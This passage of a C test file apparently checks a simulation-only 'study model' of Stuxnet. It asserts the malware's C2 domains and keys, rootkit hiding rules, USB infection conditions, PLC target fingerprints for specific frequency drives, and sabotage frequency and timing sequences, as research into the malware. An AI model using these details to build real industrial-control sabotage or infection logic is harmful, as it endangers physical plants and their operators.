/*
 * test_study.c -- invariant checks for the study model.
 *
 * These tests exercise arithmetic and state transitions, not Windows.  Build
 * with `make check`; the program never touches the network or the filesystem.
 */
#include "stuxnet.h"

#include <limits.h>
#include <stdio.h>
#include <string.h>

static unsigned failures;

#define CHECK(cond)                                                        \
    do {                                                                   \
        if (!(cond)) {                                                     \
            fprintf(stderr, "FAIL %s:%d: %s\n", __FILE__, __LINE__, #cond); \
            ++failures;                                                    \
        }                                                                  \
    } while (0)

#define REQUIRE(cond)                                                      \
    do {                                                                   \
        if (!(cond)) {                                                     \
            fprintf(stderr, "FAIL %s:%d: %s\n", __FILE__, __LINE__, #cond); \
            ++failures;                                                    \
            return;                                                        \
        }                                                                  \
    } while (0)

static void put16(uint8_t *p, uint16_t v)
{
    p[0] = (uint8_t)(v & 0xffu);
    p[1] = (uint8_t)(v >> 8);
}

static void put32(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)(v & 0xffu);
    p[1] = (uint8_t)((v >> 8) & 0xffu);
    p[2] = (uint8_t)((v >> 16) & 0xffu);
    p[3] = (uint8_t)((v >> 24) & 0xffu);
}

static void test_dossier_transcription(void)
{
    static const uint8_t request_key[31] = {
        0x67, 0xA9, 0x6E, 0x28, 0x90, 0x0D, 0x58, 0xD6, 0xA4, 0x5D,
        0xE2, 0x72, 0x66, 0xC0, 0x4A, 0x57, 0x88, 0x5A, 0xB0, 0x5C,
        0x6E, 0x45, 0x56, 0x1A, 0xBD, 0x7C, 0x71, 0x5E, 0x42, 0xE4,
        0xC1
    };
    static const uint8_t response_key[31] = {
        0xF1, 0x17, 0xFA, 0x1C, 0xE2, 0x33, 0xC1, 0xD7, 0xBB, 0x77,
        0x26, 0xC0, 0xE4, 0x96, 0x15, 0xC4, 0x62, 0x2E, 0x2D, 0x18,
        0x95, 0xF0, 0xD8, 0xAD, 0x4B, 0x23, 0xBA, 0xDC, 0x4F, 0xD7,
        0x0C
    };
    const uint8_t example[] = { 0x12, 0x34 };
    char hex[5];

    CHECK(memcmp(stux_c2_request_key, request_key, sizeof(request_key)) == 0);
    CHECK(memcmp(stux_c2_response_key, response_key, sizeof(response_key)) == 0);
    REQUIRE(stux_c2_hex_encode(example, sizeof(example), hex, sizeof(hex)) == 4u);
    CHECK(strcmp(hex, "1234") == 0);

    CHECK(STUX_SDB_PROFIBUS_OFFSET == 0x50u);
    CHECK(STUX_SDB_PROFIBUS_VALUE == UINT32_C(0x0100CB2C));
    CHECK(STUX_VACON_ID == 0x9500u);
    CHECK(STUX_FARARO_PAYA_ID == 0x7050u);
    CHECK(STUX_PROFIBUS_DEVICE_MIN == 33u);
}

static void test_reconstructed_conventions(void)
{
    CHECK(STUX_DP_FIELDBUS_CONTROL_BIT == 0x0400u);
    CHECK(STUX_C2_FLAG_SIEMENS_PRESENT == 0x08u);
}

static void test_config_and_time(void)
{
    stux_config cfg;
    stux_config in;
    uint8_t block[STUX_CONFIG_STUDY_LEN];
    const uint64_t deadline =
        stux_filetime_from_ymd(STUX_USB_STOP_YEAR, STUX_USB_STOP_MONTH,
                               STUX_USB_STOP_DAY, 0u, 0u, 0u);

    CHECK(deadline == UINT64_C(129849696000000000));
    CHECK(stux_filetime_from_ymd(1601u, 1u, 1u, 0u, 0u, 0u) == 0u);
    CHECK(stux_filetime_from_ymd(2012u, 13u, 1u, 0u, 0u, 0u) == 0u);
    CHECK(stux_filetime_from_ymd(2012u, 2u, 29u, 0u, 0u, 0u) != 0u);
    CHECK(stux_filetime_from_ymd(2011u, 2u, 29u, 0u, 0u, 0u) == 0u);
    CHECK(stux_filetime_from_ymd(2012u, 2u, 31u, 0u, 0u, 0u) == 0u);
    CHECK(stux_filetime_from_ymd(2012u, 4u, 31u, 0u, 0u, 0u) == 0u);
    CHECK(stux_filetime_from_ymd(60056u, 5u, 28u, 5u, 36u, 10u) ==
          UINT64_C(18446744073700000000));
    CHECK(stux_filetime_from_ymd(60056u, 5u, 28u, 5u, 36u, 11u) == 0u);
    CHECK(stux_filetime_from_ymd(60057u, 1u, 1u, 0u, 0u, 0u) == 0u);
    CHECK(stux_filetime_from_ymd(UINT_MAX, 1u, 1u, 0u, 0u, 0u) == 0u);

    stux_config_defaults(&cfg);
    CHECK(strcmp(cfg.good_domain_1, "windowsupdate.com") == 0);
    CHECK(strcmp(cfg.good_domain_2, "msn.com") == 0);
    CHECK(strcmp(cfg.c2_host_1, "www.mypremierfutbol.com") == 0);
    CHECK(strcmp(cfg.c2_host_2, "www.todaysfutbol.com") == 0);
    CHECK(cfg.usb_min_files == 3u);
    CHECK(cfg.usb_min_free_bytes == 5u * 1024u * 1024u);
    CHECK(cfg.usb_setup_deadline == deadline);

    cfg.sequence_id = 0x89abcdefu;
    cfg.field_14 = 0x5au;
    cfg.report_source = 0x11223344u;
    cfg.usb_min_files = 7u;
    memcpy(cfg.s7p_path, "c:\\project\\proj.s7p",
           sizeof("c:\\project\\proj.s7p"));

    CHECK(stux_config_write(&cfg, block, 0x100u) == 0u);
    CHECK(!stux_config_read(&in, block, 0x14u));
    REQUIRE(stux_config_write(&cfg, block, sizeof(block)) == sizeof(block));
    CHECK(block[STUX_CFG_OFF_SEQUENCE_ID + 0] == 0xefu);
    CHECK(block[STUX_CFG_OFF_SEQUENCE_ID + 3] == 0x89u);
    CHECK(strcmp((const char *)block + STUX_CFG_OFF_C2_HOST_1,
                 "www.mypremierfutbol.com") == 0);

    REQUIRE(stux_config_read(&in, block, sizeof(block)));
    CHECK(in.sequence_id == cfg.sequence_id);
    CHECK(in.field_14 == cfg.field_14);
    CHECK(in.report_source == cfg.report_source);
    CHECK(in.usb_min_files == cfg.usb_min_files);
    CHECK(strcmp(in.s7p_path, cfg.s7p_path) == 0);
    CHECK(strcmp(in.c2_url_2, "/index.php") == 0);

    /* A very short block keeps documented defaults for absent strings. */
    memset(block, 0, sizeof(block));
    REQUIRE(stux_config_read(&in, block, 0x15u));
    CHECK(strcmp(in.c2_host_1, "www.mypremierfutbol.com") == 0);

    memset(block, 0, sizeof(block));
    block[STUX_CFG_OFF_C2_HOST_1] = 'X';
    REQUIRE(stux_config_read(&in, block, STUX_CFG_OFF_C2_HOST_1 + 1u));
    CHECK(strcmp(in.c2_host_1, "www.mypremierfutbol.com") == 0);

    memset(block, 0, sizeof(block));
    memset(block + STUX_CFG_OFF_S7P_PATH, 'X', STUX_CFG_STR_LEN);
    REQUIRE(stux_config_read(&in, block,
                             STUX_CFG_OFF_S7P_PATH + STUX_CFG_STR_LEN));
    CHECK(memcmp(in.s7p_path, block + STUX_CFG_OFF_S7P_PATH,
                 STUX_CFG_STR_LEN - 1u) == 0);
    CHECK(in.s7p_path[STUX_CFG_STR_LEN - 1u] == '\0');
}

static void test_rootkit_and_usb(void)
{
    stux_config cfg;
    stux_volume volume;
    const uint64_t start = stux_filetime_from_ymd(2010u, 8u, 25u, 12u, 0u, 0u);
    const uint64_t now = start + 7u * STUX_FILETIME_TICKS_PER_DAY;
    const uint64_t age_limit = start + 21u * STUX_FILETIME_TICKS_PER_DAY;

    CHECK(stux_rootkit_hides_file("Copy of Shortcut to.lnk", 4171u));
    CHECK(stux_rootkit_hides_file("E:\\Copy of Shortcut to.LNK", 4171u));
    CHECK(!stux_rootkit_hides_file("Copy of Shortcut to.lnk", 4170u));
    CHECK(!stux_rootkit_hides_file("notes.txt", 4171u));
    CHECK(stux_rootkit_hides_file("~WTR4141.tmp", 25720u));
    CHECK(stux_rootkit_hides_file("~wtr4132.TMP", 500000u));
    CHECK(stux_rootkit_hides_file("~WTR0000.tmp", 4096u));
    CHECK(stux_rootkit_hides_file("~WTR0000.tmp", 8u * 1024u * 1024u));
    CHECK(!stux_rootkit_hides_file("~WTR0000.tmp", 4095u));
    CHECK(!stux_rootkit_hides_file("~WTR0000.tmp", 8u * 1024u * 1024u + 1u));
    CHECK(!stux_rootkit_hides_file("~WTR4133.tmp", 25720u));
    CHECK(!stux_rootkit_hides_file("~WTR41a1.tmp", 25720u));
    CHECK(!stux_rootkit_hides_file("~WTR4141.tmp.bak", 25720u));

    stux_config_defaults(&cfg);
    CHECK(cfg.usb_infect_before == 0u);
    cfg.infection_start = start;
    volume.free_bytes = STUX_USB_MIN_FREE_BYTES;
    volume.file_count = STUX_USB_MIN_FILES;
    volume.recently_infected = false;

    CHECK(stux_usb_should_infect(now, &cfg, &volume));
    volume.recently_infected = true;
    CHECK(!stux_usb_should_infect(now, &cfg, &volume));
    volume.recently_infected = false;
    volume.file_count = STUX_USB_MIN_FILES - 1u;
    CHECK(!stux_usb_should_infect(now, &cfg, &volume));
    volume.file_count = STUX_USB_MIN_FILES;
    volume.free_bytes = STUX_USB_MIN_FREE_BYTES - 1u;
    CHECK(!stux_usb_should_infect(now, &cfg, &volume));
    volume.free_bytes = STUX_USB_MIN_FREE_BYTES;

    CHECK(stux_usb_should_infect(start + 20u * STUX_FILETIME_TICKS_PER_DAY,
                                 &cfg, &volume));
    CHECK(stux_usb_should_infect(age_limit - 1u, &cfg, &volume));
    CHECK(!stux_usb_should_infect(age_limit, &cfg, &volume));
    CHECK(!stux_usb_should_infect(age_limit + 1u, &cfg, &volume));
    CHECK(!stux_usb_should_infect(start - 1u, &cfg, &volume));
    CHECK(!stux_usb_should_infect(cfg.usb_setup_deadline, &cfg, &volume));

    cfg.infection_start = 0u;
    CHECK(stux_usb_should_infect(now, &cfg, &volume));
    CHECK(!stux_usb_should_infect(cfg.usb_setup_deadline, &cfg, &volume));
    cfg.usb_setup_deadline = 0u;
    CHECK(stux_usb_should_infect(now, &cfg, &volume));
    cfg.usb_uninfect = 1u;
    CHECK(!stux_usb_should_infect(now, &cfg, &volume));
}

static void build_sdb(uint8_t *sdb, size_t size, bool cp342_5,
                      unsigned vacon, unsigned fararo)
{
    size_t at = 0x60u;

    memset(sdb, 0, size);
    if (cp342_5) {
        put32(sdb + STUX_SDB_PROFIBUS_OFFSET, STUX_SDB_PROFIBUS_VALUE);
    }
    for (unsigned i = 0; i < vacon && at + 2u <= size; ++i) {
        put16(sdb + at, STUX_VACON_ID);
        at += 2u;
    }
    for (unsigned i = 0; i < fararo && at + 2u <= size; ++i) {
        put16(sdb + at, STUX_FARARO_PAYA_ID);
        at += 2u;
    }
}

static void test_fingerprint_and_dp(void)
{
    uint8_t sdb[0x60u + 40u * 2u];
    stux_bytes_view view;
    stux_plc_fingerprint fp;

    build_sdb(sdb, sizeof(sdb), true, 20u, 13u);
    view.data = sdb;
    view.length = sizeof(sdb);
    stux_plc_fingerprint_sdb(&view, 1u, &fp);
    CHECK(fp.cp342_5_present);
    CHECK(fp.cp342_5_blocks == 1u);
    CHECK(fp.vacon_hits == 20u);
    CHECK(fp.fararo_paya_hits == 13u);
    CHECK(fp.profibus_hits == 33u);
    CHECK(fp.profile == STUX_PROFILE_A);

    build_sdb(sdb, sizeof(sdb), true, 13u, 20u);
    stux_plc_fingerprint_sdb(&view, 1u, &fp);
    CHECK(fp.profile == STUX_PROFILE_B);

    build_sdb(sdb, sizeof(sdb), false, 20u, 13u);
    stux_plc_fingerprint_sdb(&view, 1u, &fp);
    CHECK(fp.profile == STUX_PROFILE_NONE);

    build_sdb(sdb, sizeof(sdb), true, 20u, 12u);
    stux_plc_fingerprint_sdb(&view, 1u, &fp);
    CHECK(fp.profibus_hits == 32u);
    CHECK(fp.profile == STUX_PROFILE_NONE);

    build_sdb(sdb, sizeof(sdb), true, 17u, 17u);
    stux_plc_fingerprint_sdb(&view, 1u, &fp);
    CHECK(fp.profile == STUX_PROFILE_NONE); /* tie: source says nothing */

    uint8_t record[32];
    stux_dp_record parsed;
    memset(record, 0, sizeof(record));
    put16(record + STUX_DP_OFF_STATUS, STUX_DP_FIELDBUS_CONTROL_BIT);
    put16(record + STUX_DP_OFF_ACTUAL, 0xff9cu); /* -100 */
    put16(record + STUX_DP_OFF_PD1, 1064u);
    REQUIRE(stux_dp_parse_record(record, sizeof(record), false, &parsed));
    CHECK(parsed.fieldbus_control);
    CHECK(parsed.reverse);
    CHECK(parsed.actual == -100);
    CHECK(parsed.pd1_hz == 1064.0);
    CHECK(parsed.in_normal_band);

    put16(record + STUX_DP_OFF_PD1, 10640u);
    REQUIRE(stux_dp_parse_record(record, sizeof(record), true, &parsed));
    CHECK(parsed.pd1_hz == 1064.0);
    CHECK(parsed.in_normal_band);

    put16(record + STUX_DP_OFF_PD1, 500u);
    REQUIRE(stux_dp_parse_record(record, sizeof(record), false, &parsed));
    CHECK(!parsed.in_normal_band);
    CHECK(!stux_dp_parse_record(record, 27u, false, &parsed));

    uint8_t frame[STUX_DP_RECORD_MIN_BYTES * STUX_DP_RECORDS_PER_FRAME];
    stux_dp_frame frame_out;
    for (unsigned i = 0; i < STUX_DP_RECORDS_PER_FRAME; ++i) {
        uint8_t *rec = frame + (size_t)i * STUX_DP_RECORD_MIN_BYTES;
        memset(rec, 0, STUX_DP_RECORD_MIN_BYTES);
        put16(rec + STUX_DP_OFF_STATUS, STUX_DP_FIELDBUS_CONTROL_BIT);
        put16(rec + STUX_DP_OFF_PD1, 1000u);
    }
    REQUIRE(stux_dp_parse_frame(frame, sizeof(frame),
                                STUX_DP_RECORD_MIN_BYTES, &frame_out));
    CHECK(frame_out.records_seen == STUX_DP_RECORDS_PER_FRAME);
    CHECK(frame_out.fieldbus_on_count == STUX_DP_RECORDS_PER_FRAME);
    CHECK(frame_out.normal_frequency_count == STUX_DP_RECORDS_PER_FRAME);
    CHECK(!stux_dp_parse_frame(frame, sizeof(frame) - 1u,
                               STUX_DP_RECORD_MIN_BYTES, &frame_out));
    CHECK(!stux_dp_parse_frame(frame, sizeof(frame), 30u, &frame_out));

    CHECK(stux_ab_in_normal_band(807.0));
    CHECK(stux_ab_in_normal_band(1210.0));
    CHECK(!stux_ab_in_normal_band(806.9));
    CHECK(!stux_ab_in_normal_band(1210.1));
}

static void test_dp_frame_units(void)
{
    uint8_t frame[STUX_DP_RECORD_MAX_BYTES * STUX_DP_RECORDS_PER_FRAME];
    stux_dp_frame parsed;
    stux_dp_record single;

    for (unsigned stride = STUX_DP_RECORD_MIN_BYTES;
         stride <= STUX_DP_RECORD_MAX_BYTES;
         stride += STUX_DP_RECORD_MAX_BYTES - STUX_DP_RECORD_MIN_BYTES) {
        memset(frame, 0, sizeof(frame));
        for (unsigned i = 0; i < 3u; ++i) {
            const unsigned index = (i == 2u) ? 30u : i;
            uint8_t *record = frame + (size_t)index * stride;
            put16(record + STUX_DP_OFF_STATUS, STUX_DP_FIELDBUS_CONTROL_BIT);
        }
        put16(frame + STUX_DP_OFF_PD1, 1000u);
        put16(frame + stride + STUX_DP_OFF_PD1, 900u);
        put16(frame + (size_t)30u * stride + STUX_DP_OFF_PD1, 10000u);

        REQUIRE(stux_dp_parse_frame(frame, (size_t)stride * 31u,
                                    stride, &parsed));
        CHECK(parsed.decihertz);
        CHECK(parsed.records[0].pd1_hz == 100.0);
        CHECK(parsed.records[1].pd1_hz == 90.0);
        CHECK(parsed.records[30].pd1_hz == 1000.0);
        CHECK(parsed.normal_frequency_count == 1u);

        REQUIRE(stux_dp_parse_record(frame, stride, true, &single));
        CHECK(single.pd1_hz == 100.0);
        CHECK(!single.in_normal_band);

        put16(frame + (size_t)30u * stride + STUX_DP_OFF_PD1, 1210u);
        REQUIRE(stux_dp_parse_frame(frame, (size_t)stride * 31u,
                                    stride, &parsed));
        CHECK(!parsed.decihertz);
        CHECK(parsed.records[0].pd1_hz == 1000.0);
        CHECK(parsed.records[1].pd1_hz == 900.0);
        CHECK(parsed.records[30].pd1_hz == 1210.0);
        CHECK(parsed.normal_frequency_count == 3u);
    }
}

static void test_sequence_ab(void)
{
    stux_ab_machine machine;
    stux_ab_burst burst;
    unsigned minutes;

    CHECK(stux_ab_frame_count(STUX_PROFILE_A, 1u, false) == 145u);
    CHECK(stux_ab_frame_count(STUX_PROFILE_A, 1u, true) == 2u);
    CHECK(stux_ab_frame_count(STUX_PROFILE_A, 2u, false) == 127u);
    CHECK(stux_ab_frame_count(STUX_PROFILE_A, 2u, true) == 36u);
    CHECK(stux_ab_frame_count(STUX_PROFILE_B, 1u, false) == 34u);
    CHECK(stux_ab_frame_count(STUX_PROFILE_B, 1u, true) == 23u);
    CHECK(stux_ab_frame_count(STUX_PROFILE_B, 2u, false) == 32u);
    CHECK(stux_ab_frame_count(STUX_PROFILE_B, 2u, true) == 27u);
    CHECK(stux_ab_target_hz(STUX_PROFILE_A, 1u, false) == 1410u);
    CHECK(stux_ab_target_hz(STUX_PROFILE_A, 1u, true) == 0u);
    CHECK(stux_ab_target_hz(STUX_PROFILE_A, 2u, false) == 2u);
    CHECK(stux_ab_target_hz(STUX_PROFILE_A, 2u, true) == 1064u);
    CHECK(stux_ab_target_hz(STUX_PROFILE_B, 1u, false) == 0u);
    CHECK(stux_ab_target_hz(STUX_PROFILE_B, 1u, true) == 0u);
    CHECK(stux_ab_target_hz(STUX_PROFILE_B, 2u, false) == 0u);
    CHECK(stux_ab_target_hz(STUX_PROFILE_B, 2u, true) == 0u);

    stux_ab_init(&machine, STUX_PROFILE_NONE);
    CHECK(machine.profile == STUX_PROFILE_NONE);
    memset(&burst, 0x5a, sizeof(burst));
    CHECK(!stux_ab_minute(&machine, 60u, &burst));
    CHECK(burst.sequence == 0u && burst.frames == 0u);
    CHECK(machine.total_minutes == 0u);
    CHECK(machine.events == STUX_AB_EVENT_START);
    CHECK(!stux_ab_sync_now(&machine, NULL));

    stux_ab_init(&machine, STUX_PROFILE_A);
    CHECK(machine.state == STUX_AB_STATE_1);
    CHECK(machine.events == STUX_AB_EVENT_START);
    CHECK(machine.sequence == 1u);

    minutes = 0;
    while (machine.state == STUX_AB_STATE_1 && minutes < 20000u) {
        CHECK(!stux_ab_minute(&machine, 60u, NULL));
        ++minutes;
    }
    CHECK(minutes == 18533u);
    CHECK(machine.state == STUX_AB_STATE_2);
    memset(&burst, 0x5a, sizeof(burst));
    CHECK(!stux_ab_sync_now(&machine, &burst));
    CHECK(burst.sequence == 0u && burst.frames == 0u);

    for (unsigned i = 0; i < 119u; ++i) {
        CHECK(!stux_ab_minute(&machine, 0u, NULL));
    }
    CHECK(machine.state == STUX_AB_STATE_2);
    REQUIRE(stux_ab_minute(&machine, 0u, &burst));
    CHECK(machine.state == STUX_AB_STATE_3);
    CHECK(machine.original_ob_suspended);
    CHECK(burst.sequence == 1u && !burst.tail);
    CHECK(burst.frames == 145u && burst.target_hz == 1410u);

    for (unsigned i = 0; i < 14u; ++i) {
        CHECK(!stux_ab_minute(&machine, 0u, NULL));
        CHECK(machine.state == STUX_AB_STATE_3);
    }
    REQUIRE(stux_ab_minute(&machine, 0u, &burst));
    CHECK(machine.state == STUX_AB_STATE_1);
    CHECK(machine.events == 0u);
    CHECK(machine.cycles_completed == 1u);
    CHECK(machine.sequence == 2u);
    CHECK(!machine.original_ob_suspended);
    CHECK(burst.sequence == 1u && burst.tail);
    CHECK(burst.frames == 2u && burst.target_hz == 0u);

    minutes = 0;
    while (machine.state == STUX_AB_STATE_1 && minutes < 40000u) {
        CHECK(!stux_ab_minute(&machine, 60u, NULL));
        ++minutes;
    }
    CHECK(minutes == 38319u);
    CHECK(machine.state == STUX_AB_STATE_2);
    for (unsigned i = 0; i < 119u; ++i) {
        CHECK(!stux_ab_minute(&machine, 0u, NULL));
    }
    REQUIRE(stux_ab_minute(&machine, 0u, &burst));
    CHECK(machine.state == STUX_AB_STATE_3);
    CHECK(burst.sequence == 2u && !burst.tail);
    CHECK(burst.frames == 127u && burst.target_hz == 2u);
    for (unsigned i = 0; i < 49u; ++i) {
        CHECK(!stux_ab_minute(&machine, 0u, NULL));
    }
    REQUIRE(stux_ab_minute(&machine, 0u, &burst));
    CHECK(machine.state == STUX_AB_STATE_1);
    CHECK(machine.cycles_completed == 2u);
    CHECK(machine.sequence == 1u);
    CHECK(burst.sequence == 2u && burst.tail);
    CHECK(burst.frames == 36u && burst.target_hz == 1064u);

    /* Per-minute cap and DB890-style synchronisation. */
    stux_ab_init(&machine, STUX_PROFILE_B);
    CHECK(!stux_ab_minute(&machine, 1000u, NULL));
    CHECK(machine.events == STUX_AB_EVENT_START + 60u);

    stux_ab_init(&machine, STUX_PROFILE_B);
    CHECK(stux_ab_sync_now(&machine, NULL));
    CHECK(machine.state == STUX_AB_STATE_3);

    stux_ab_init(&machine, STUX_PROFILE_B);
    REQUIRE(stux_ab_sync_now(&machine, &burst));
    CHECK(machine.state == STUX_AB_STATE_3);
    CHECK(burst.sequence == 1u && !burst.tail && burst.frames == 34u);
    CHECK(burst.target_hz == 0u);
    CHECK(!stux_ab_sync_now(&machine, &burst));
    CHECK(burst.sequence == 0u && burst.frames == 0u);

    /* An error in a burst makes the post-cycle state 0, not state 1. */
    stux_ab_latch_error(&machine);
    for (unsigned i = 0; i < 14u; ++i) {
        CHECK(!stux_ab_minute(&machine, 0u, NULL));
    }
    CHECK(machine.state == STUX_AB_STATE_3);
    REQUIRE(stux_ab_minute(&machine, 0u, &burst));
    CHECK(machine.state == STUX_AB_STATE_0);
    CHECK(machine.events == 0u);
    CHECK(machine.sequence == 2u);
    CHECK(burst.sequence == 1u && burst.tail && burst.target_hz == 0u);
    for (unsigned i = 0; i < 299u; ++i) {
        CHECK(!stux_ab_minute(&machine, 0u, NULL));
        CHECK(machine.state == STUX_AB_STATE_0);
    }
    CHECK(!stux_ab_minute(&machine, 0u, NULL));
    CHECK(machine.state == STUX_AB_STATE_1);

    stux_ab_init(&machine, STUX_PROFILE_B);
    REQUIRE(stux_ab_sync_now(&machine, &burst));
    stux_ab_latch_error(&machine);
    for (unsigned i = 0; i < 14u; ++i) {
        CHECK(!stux_ab_minute(&machine, 0u, NULL));
    }
    REQUIRE(stux_ab_minute(&machine, 0u, &burst));
    CHECK(machine.state == STUX_AB_STATE_0);
    REQUIRE(stux_ab_sync_now(&machine, &burst));
    CHECK(machine.state == STUX_AB_STATE_3);
    CHECK(burst.sequence == 2u && !burst.tail && burst.frames == 32u);
}

static void test_sequence_c(void)
{
    unsigned total_count = 0;
    unsigned total_affected = 0;
    bool selected[STUX_SEQ_C_PERIPHERALS];
    bool wrapped[STUX_SEQ_C_PERIPHERALS];
    stux_sequence_c_activity activity;
    stux_sequence_c_install install;

    CHECK(STUX_SEQ_C_RECORDING_SECONDS == 21u);
    CHECK(STUX_SEQ_C_STATE3_BREAK_SEC == 120u);
    CHECK(STUX_SEQ_C_STATE5_TO_6_SEC == 173u);
    CHECK(STUX_SEQ_C_STATE6_SEC == 418u);
    CHECK(STUX_SEQ_C_CYCLE_ERROR_SEC == 7u);
    CHECK(STUX_SEQ_C_WAIT_SUM_DAYS == 297u);
    CHECK(STUX_SEQ_C_WAIT_SINGLE_DAYS == 35u);
    CHECK(STUX_SEQ_C_WAIT_MIN_DAYS == 3u);

    for (unsigned i = 0; i < STUX_SEQ_C_CLUSTERS; ++i) {
        total_count += stux_sequence_c_clusters[i].peripheral_count;
        total_affected += stux_sequence_c_clusters[i].affected_count;
    }
    CHECK(total_count == STUX_SEQ_C_PERIPHERALS);
    CHECK(total_affected == STUX_SEQ_C_AFFECTED_TOTAL);

    memset(selected, 0, sizeof(selected));
    CHECK(stux_sequence_c_select(4u, 6u, selected) == 6u);
    CHECK(selected[14] && selected[15] && selected[16] && selected[17] &&
          selected[20] && selected[21]);
    CHECK(!selected[18] && !selected[19] && !selected[13] && !selected[22]);

    memset(wrapped, 0, sizeof(wrapped));
    CHECK(stux_sequence_c_select(4u, 14u, wrapped) == 6u);
    CHECK(memcmp(selected, wrapped, sizeof(selected)) == 0);

    memset(selected, 0, sizeof(selected));
    CHECK(stux_sequence_c_select(9u, 0u, selected) == 0u);
    CHECK(stux_sequence_c_select(STUX_SEQ_C_CLUSTERS, 0u, selected) == 0u);
    for (unsigned i = 0; i < STUX_SEQ_C_PERIPHERALS; ++i) {
        CHECK(!selected[i]);
    }

    memset(selected, 0, sizeof(selected));
    total_count = 0;
    for (unsigned i = 0; i < STUX_SEQ_C_CLUSTERS; ++i) {
        total_count += stux_sequence_c_select(i, 0u, selected);
    }
    CHECK(total_count == STUX_SEQ_C_AFFECTED_TOTAL);
    unsigned marked = 0;
    for (unsigned i = 0; i < STUX_SEQ_C_PERIPHERALS; ++i) {
        if (selected[i]) {
            ++marked;
        }
    }
    CHECK(marked == STUX_SEQ_C_AFFECTED_TOTAL);

    for (unsigned i = 0; i < STUX_SEQ_C_GROUPS; ++i) {
        activity.active_seconds[i] = 36u * STUX_SECONDS_PER_DAY;
    }
    activity.active_seconds[1] = 3u * STUX_SECONDS_PER_DAY - 1u;
    CHECK(!stux_sequence_c_ready(&activity));
    activity.active_seconds[1] = 3u * STUX_SECONDS_PER_DAY;
    CHECK(stux_sequence_c_ready(&activity));
    for (unsigned i = 0; i < STUX_SEQ_C_GROUPS; ++i) {
        activity.active_seconds[i] = 35u * STUX_SECONDS_PER_DAY;
    }
    CHECK(!stux_sequence_c_ready(&activity));
    activity.active_seconds[0] += 1u;
    CHECK(stux_sequence_c_ready(&activity));
    for (unsigned i = 0; i < STUX_SEQ_C_GROUPS; ++i) {
        activity.active_seconds[i] = 2u * STUX_SECONDS_PER_DAY;
    }
    activity.active_seconds[0] = 40u * STUX_SECONDS_PER_DAY;
    CHECK(!stux_sequence_c_ready(&activity)); /* all groups need >= 3 days */
    for (unsigned i = 0; i < STUX_SEQ_C_GROUPS; ++i) {
        activity.active_seconds[i] = 50u * STUX_SECONDS_PER_DAY;
    }
    /* Keep the published sum branch although the single-group branch subsumes it. */
    CHECK(stux_sequence_c_ready(&activity)); /* sum > 297 days */

    stux_sequence_c_failed_install(&install);
    CHECK(!install.db8061_created);
    CHECK(!install.ob1_modified);
    CHECK(install.sdb0_record_inserted);
    CHECK(install.sdb0_timestamp_incremented);
    CHECK(install.sdb4_timestamp_updated);
    CHECK(install.ob80_present_or_created);
    CHECK(install.reason != NULL);
}

static void test_catalog(void)
{
    static const char *const intercepted[16] = {
        "s7blk_read",
        "s7blk_write",
        "s7blk_findfirst",
        "s7blk_findnext",
        "s7blk_delete",
        "s7db_open",
        "s7db_close",
        "s7ag_read_szl",
        "s7_event",
        "s7ag_test",
        "s7ag_link_in",
        "s7ag_bub_cycl_read_create",
        "s7ag_bub_read_var",
        "s7ag_bub_write_var",
        "s7ag_bub_read_var_seg",
        "s7ag_bub_write_var_seg"
    };

    CHECK(stux_export_count == 21u);
    CHECK(stux_load_target_count == 4u);
    CHECK(STUX_S7_ORIGINAL_EXPORTS == 109u);
    CHECK(STUX_S7_FORWARDED_EXPORTS == 93u);
    REQUIRE(STUX_S7_INTERCEPTED_EXPORTS == 16u);
    CHECK(STUX_S7_FORWARDED_EXPORTS + STUX_S7_INTERCEPTED_EXPORTS ==
          STUX_S7_ORIGINAL_EXPORTS);
    for (unsigned i = 0; i < 16u; ++i) {
        REQUIRE(stux_s7_intercepted_exports[i] != NULL);
        CHECK(strcmp(stux_s7_intercepted_exports[i], intercepted[i]) == 0);
    }
    CHECK(stux_usb_file_count == 6u);

    REQUIRE(stux_resource_count == 13u);
    REQUIRE(stux_resources[0].id == 201u && stux_resources[1].id == 202u &&
            stux_resources[11].id == 242u);
    REQUIRE(stux_resources[0].filename_or_use != NULL &&
            stux_resources[1].filename_or_use != NULL &&
            stux_resources[11].filename_or_use != NULL);
    CHECK(strcmp(stux_resources[0].filename_or_use, "mrxcls.sys") == 0);
    CHECK(stux_resources[0].size_march_2010 == 26616u);
    CHECK(strcmp(stux_resources[11].filename_or_use, "mrxnet.sys") == 0);
    CHECK(stux_resources[11].size_march_2010 == 17400u);
    CHECK(strcmp(stux_resources[1].filename_or_use,
                 "filename withheld; xyz.dll is only the dossier alias") == 0);
}

static void test_plc_proxy(void)
{
    stux_plc plc;
    const stux_plc_block *view = NULL;
    const char *names[32];
    static const char *const expected_names[] = { "OB1", "OB35", "DP_RECV" };

    stux_plc_init(&plc);
    CHECK(plc.count == 3u);
    CHECK(stux_s7blk_read(&plc, "OB1", &view) == STUX_READ_OK);
    CHECK(stux_s7blk_read(&plc, "FC1865", &view) == STUX_READ_NOT_FOUND);

    CHECK(stux_plc_infect_ab(&plc, STUX_PROFILE_A));
    CHECK(plc.rootkit_active);
    CHECK(stux_s7blk_read(&plc, "DP_RECV", &view) ==
          STUX_READ_OK_ORIGINAL_DP_RECV);
    REQUIRE(view != NULL);
    CHECK(view->clean_dp_recv_alias);
    CHECK(stux_s7blk_read(&plc, "FC1865", &view) ==
          STUX_READ_ERROR_HIDDEN);
    CHECK(stux_s7blk_read(&plc, "FC1869", &view) ==
          STUX_READ_ERROR_HIDDEN);
    CHECK(stux_s7blk_read(&plc, "DB890", &view) ==
          STUX_READ_ERROR_HIDDEN);
    CHECK(stux_s7blk_read(&plc, "OB1", &view) ==
          STUX_READ_OK_CLEANED_ON_THE_FLY);
    CHECK(stux_s7blk_read(&plc, "OB35", &view) ==
          STUX_READ_OK_CLEANED_ON_THE_FLY);
    CHECK(stux_s7blk_read(&plc, "OB80", &view) == STUX_READ_NOT_FOUND);

    CHECK(stux_s7blk_write(&plc, "OB1") == STUX_WRITE_OK_REINFECTED_OB);
    CHECK(stux_s7blk_write(&plc, "DP_RECV") ==
          STUX_WRITE_OK_REDIRECTED_TO_FC1869);
    CHECK(stux_s7blk_write(&plc, "DP_RECV") ==
          STUX_WRITE_ERROR_DP_RECV_ALREADY_WRITTEN);
    CHECK(stux_s7blk_write(&plc, "NOPE") == STUX_WRITE_NOT_FOUND);

    const size_t visible = stux_s7blk_enumerate(&plc, names, 32u);
    REQUIRE(visible == sizeof(expected_names) / sizeof(expected_names[0]));
    for (size_t i = 0; i < visible; ++i) {
        CHECK(strcmp(names[i], "FC1865") != 0);
